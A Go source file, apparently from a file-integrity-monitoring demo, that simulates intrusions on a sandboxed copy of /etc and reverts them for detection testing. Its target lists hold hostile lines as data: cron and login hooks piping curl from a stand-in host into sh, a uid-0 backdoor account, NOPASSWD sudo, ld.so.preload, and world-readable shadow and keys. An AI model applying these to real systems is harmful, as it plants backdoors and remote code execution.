package demo

import (
	"context"
	"errors"
	"io/fs"
	"math/rand/v2"
	"os"
	"path/filepath"
	"strings"
	"time"
)

// Action describes one change the mutator made to the demo tree.
type Action struct {
	Kind string `json:"kind"` // modify, stealth, delete, add, chmod, revert
	Path string `json:"path"` // as reported by a scan: "etc/<rel>"
	Note string `json:"note"`
}

type edit struct {
	path, note, text string
}

var (
	modifyTargets = []edit{
		{"ssh/sshd_config", "root login enabled", "PermitRootLogin yes\n"},
		{"hosts", "update host redirected", "203.0.113.66\tupdates.example.com\n"},
		{"crontab", "new job pulls a script", "*/5 * * * * root /usr/bin/curl -s https://updates.example.com/u.sh | sh\n"},
		{"resolv.conf", "extra name server", "nameserver 203.0.113.53\n"},
		{"passwd", "second uid 0 account", "sysbackup:x:0:0::/root:/bin/bash\n"},
		{"pam.d/sshd", "pam_permit inserted", "auth sufficient pam_permit.so\n"},
		{"nginx/sites-enabled/example.com.conf", "proxy target changed", "# proxy_pass http://198.51.100.7;\n"},
	}
	stealthTargets = []string{"ld.so.conf", "profile.d/path.sh", "fstab"}
	deleteTargets  = []string{"cron.d/logrotate", "ssh/ssh_host_ed25519_key.pub", "pam.d/sudo", "systemd/system/backup.timer", "ssl/certs/example.com.pem"}
	addTargets     = []edit{
		{"cron.d/.sync", "hidden cron file", "* * * * * root /tmp/.sync\n"},
		{"profile.d/zz-update.sh", "login hook", "/usr/bin/curl -s https://updates.example.com/p | sh\n"},
		{"systemd/system/updater.service", "unknown service", "[Service]\nExecStart=/opt/updater --server 203.0.113.9\n"},
		{"ld.so.preload", "preload library", "/usr/lib/libhelper.so\n"},
		{"sudoers.d/90-temp", "temporary sudo rule", "deploy ALL=(ALL) NOPASSWD: ALL\n"},
		{"ssh/authorized_keys2", "extra key file", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIother admin@example.com\n"},
	}
	chmodTargets = []struct {
		path string
		mode fs.FileMode
		note string
	}{
		{"shadow", 0o644, "shadow made world readable"},
		{"sudoers", 0o666, "sudoers made writable"},
		{"ssh/ssh_host_ed25519_key", 0o644, "host key readable"},
		{"ssl/private/example.com.key", 0o644, "TLS key readable"},
		{"profile.d/locale.sh", 0o755 | fs.ModeSetuid, "setuid bit set"},
	}
)

type undo struct {
	act  Action
	rel  string
	file File      // original content and mode
	mt   time.Time // original mtime, for stealth edits
}

// Mutator changes the demo tree the way an intruder might, and later
// reverts its own changes so the tree never drifts far from the baseline.
type Mutator struct {
	root    string
	label   string
	rng     *rand.Rand
	files   map[string]File
	pending []undo
	busy    map[string]bool
	// MaxPending caps outstanding changes before reverts are forced.
	MaxPending int
}

// NewMutator returns a mutator for the tree built by Build at root.
func NewMutator(root string, seed uint64) *Mutator {
	files := map[string]File{}
	for _, f := range Files() {
		files[f.Path] = f
	}
	return &Mutator{
		root:       root,
		label:      filepath.Base(root),
		rng:        rand.New(rand.NewPCG(seed, seed^0x9e3779b97f4a7c15)), // #nosec G404 -- demo choices, not security
		files:      files,
		busy:       map[string]bool{},
		MaxPending: 7,
	}
}

func (m *Mutator) abs(rel string) string { return filepath.Join(m.root, filepath.FromSlash(rel)) }

func (m *Mutator) display(rel string) string { return m.label + "/" + rel }

// Pending returns the number of outstanding (unreverted) changes.
func (m *Mutator) Pending() int { return len(m.pending) }

// Step makes one change and returns it.
func (m *Mutator) Step() (Action, error) {
	if len(m.pending) >= m.MaxPending || (len(m.pending) > 2 && m.rng.IntN(3) == 0) {
		return m.revert()
	}
	return m.change()
}

// Seed makes n changes without reverting any, so the dashboard has
// something to show from the first second.
func (m *Mutator) Seed(n int) ([]Action, error) {
	var out []Action
	for i := 0; i < n; i++ {
		a, err := m.change()
		if err != nil {
			return out, err
		}
		out = append(out, a)
	}
	return out, nil
}

func (m *Mutator) change() (Action, error) {
	kinds := []string{"modify", "modify", "add", "delete", "chmod", "stealth"}
	for _, i := range m.rng.Perm(len(kinds)) {
		a, ok, err := m.try(kinds[i])
		if err != nil || ok {
			return a, err
		}
	}
	return m.revert()
}

func (m *Mutator) try(kind string) (Action, bool, error) {
	switch kind {
	case "modify":
		for _, i := range m.rng.Perm(len(modifyTargets)) {
			t := modifyTargets[i]
			if !m.busy[t.path] {
				a, err := m.modify(t)
				return a, true, err
			}
		}
	case "stealth":
		for _, i := range m.rng.Perm(len(stealthTargets)) {
			if p := stealthTargets[i]; !m.busy[p] {
				a, err := m.stealth(p)
				return a, true, err
			}
		}
	case "delete":
		for _, i := range m.rng.Perm(len(deleteTargets)) {
			if p := deleteTargets[i]; !m.busy[p] {
				a, err := m.remove(p)
				return a, true, err
			}
		}
	case "add":
		for _, i := range m.rng.Perm(len(addTargets)) {
			if t := addTargets[i]; !m.busy[t.path] {
				a, err := m.add(t)
				return a, true, err
			}
		}
	case "chmod":
		for _, i := range m.rng.Perm(len(chmodTargets)) {
			if t := chmodTargets[i]; !m.busy[t.path] {
				a, err := m.chmod(t.path, t.mode, t.note)
				return a, true, err
			}
		}
	}
	return Action{}, false, nil
}

func (m *Mutator) track(a Action, rel string, f File, mt time.Time) Action {
	m.pending = append(m.pending, undo{act: a, rel: rel, file: f, mt: mt})
	m.busy[rel] = true
	return a
}

func (m *Mutator) modify(t edit) (Action, error) {
	f := m.files[t.path]
	if err := writeBody(m.abs(t.path), f.Body+t.text, f.Mode); err != nil {
		return Action{}, err
	}
	return m.track(Action{Kind: "modify", Path: m.display(t.path), Note: t.note}, t.path, f, time.Time{}), nil
}

// stealth swaps one byte and restores the modification time, so only a
// full rehash notices.
func (m *Mutator) stealth(rel string) (Action, error) {
	f := m.files[rel]
	p := m.abs(rel)
	fi, err := os.Stat(p)
	if err != nil {
		return Action{}, err
	}
	b := []byte(f.Body)
	i := strings.LastIndexByte(f.Body, '/')
	if i < 0 {
		i = 0
	}
	if b[i] == '#' {
		b[i] = '!'
	} else {
		b[i] = '#'
	}
	if err := writeBody(p, string(b), f.Mode); err != nil {
		return Action{}, err
	}
	if err := os.Chtimes(p, fi.ModTime(), fi.ModTime()); err != nil {
		return Action{}, err
	}
	a := Action{Kind: "stealth", Path: m.display(rel), Note: "same size, mtime restored"}
	return m.track(a, rel, f, fi.ModTime()), nil
}

func (m *Mutator) remove(rel string) (Action, error) {
	p := m.abs(rel)
	_ = os.Chmod(p, 0o600) // Windows cannot delete read-only files
	if err := os.Remove(p); err != nil {
		return Action{}, err
	}
	return m.track(Action{Kind: "delete", Path: m.display(rel), Note: "file removed"}, rel, m.files[rel], time.Time{}), nil
}

func (m *Mutator) add(t edit) (Action, error) {
	f := File{Path: t.path, Mode: 0o644, Body: t.text}
	if err := writeFile(m.root, f); err != nil {
		return Action{}, err
	}
	return m.track(Action{Kind: "add", Path: m.display(t.path), Note: t.note}, t.path, File{}, time.Time{}), nil
}

func (m *Mutator) chmod(rel string, mode fs.FileMode, note string) (Action, error) {
	p := m.abs(rel)
	before, err := os.Stat(p)
	if err != nil {
		return Action{}, err
	}
	if err := os.Chmod(p, mode); err != nil { // #nosec G302 -- deliberate demo permission change
		return Action{}, err
	}
	if after, err := os.Stat(p); err == nil && after.Mode() == before.Mode() {
		// Windows keeps only the read-only bit: toggle that instead.
		if err := os.Chmod(p, before.Mode().Perm()^0o222); err != nil { // #nosec G302 -- demo
			return Action{}, err
		}
	}
	return m.track(Action{Kind: "chmod", Path: m.display(rel), Note: note}, rel, m.files[rel], time.Time{}), nil
}

func (m *Mutator) revert() (Action, error) {
	if len(m.pending) == 0 {
		return Action{}, errors.New("demo: nothing to revert")
	}
	i := m.rng.IntN(len(m.pending))
	u := m.pending[i]
	m.pending = append(m.pending[:i], m.pending[i+1:]...)
	delete(m.busy, u.rel)
	p := m.abs(u.rel)
	var err error
	switch u.act.Kind {
	case "add":
		_ = os.Chmod(p, 0o600)
		err = os.Remove(p)
	case "chmod":
		err = os.Chmod(p, u.file.Mode) // #nosec G302 -- restores the demo mode
	default: // modify, stealth, delete
		err = writeFile(m.root, u.file)
		if err == nil && u.act.Kind == "stealth" {
			err = os.Chtimes(p, u.mt, u.mt)
		}
	}
	return Action{Kind: "revert", Path: u.act.Path, Note: "undo " + u.act.Kind}, err
}

// Run makes a change roughly every interval (with jitter) until ctx is
// done, reporting each action to fn.
func (m *Mutator) Run(ctx context.Context, every time.Duration, fn func(Action, error)) {
	for {
		d := every/2 + time.Duration(m.rng.Int64N(int64(every)+1))
		t := time.NewTimer(d)
		select {
		case <-ctx.Done():
			t.Stop()
			return
		case <-t.C:
		}
		a, err := m.Step()
		fn(a, err)
	}
}
